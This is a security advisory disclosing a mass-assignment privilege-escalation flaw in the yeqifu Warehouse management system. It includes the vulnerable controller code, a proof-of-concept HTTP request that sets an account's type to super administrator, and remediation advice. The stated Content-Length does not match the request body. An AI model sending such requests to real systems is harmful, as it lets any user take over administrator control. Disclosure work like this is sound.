# Warehouse — Mass Assignment Privilege Escalation (WH-VULN-002)

| Field | Value |
|-------|-------|
| **Vendor** | yeqifu |
| **Product** | Warehouse 仓库管理系统 |
| **Version** | 0.0.1-SNAPSHOT |
| **Type** | Privilege Escalation / Mass Assignment |
| **CWE** | CWE-915, CWE-269 |
| **Authentication** | Low — any authenticated user |

## Summary

`UserVo` extends `User` entity. The `updateUser` endpoint passes the entire request-bound object to `userService.updateById()` without field filtering. Attackers can set `type=0` (super administrator) on their own account.

## Vulnerable code

**File:** `src/main/java/com/yeqifu/sys/controller/UserController.java`

```java
@RequestMapping("updateUser")
public ResultObj updateUser(UserVo userVo){
    userService.updateById(userVo);
```

**File:** `src/main/java/com/yeqifu/sys/entity/User.java` — field `type`: `0` = super admin, `1` = normal user.

## Proof of Concept

```http
POST /user/updateUser HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=SESSION_AFTER_LISI_LOGIN
Content-Length: 19
Connection: close

id=4&type=0&available=1
```

**Expected:** `{"code":200,"msg":"修改成功"}` — user id=4 (`lisi`) becomes super admin; `MenuController.loadIndexLeftMenuJson` returns all menus for `type=0`.

## Impact

Instant vertical privilege escalation without role assignment or password knowledge.

## Remediation

Use a whitelist DTO for updates; never accept `type`, `pwd`, `salt` from clients; verify operator has `user:update` permission.

## References

- `POC_VERIFICATION_REPORT.md` §2
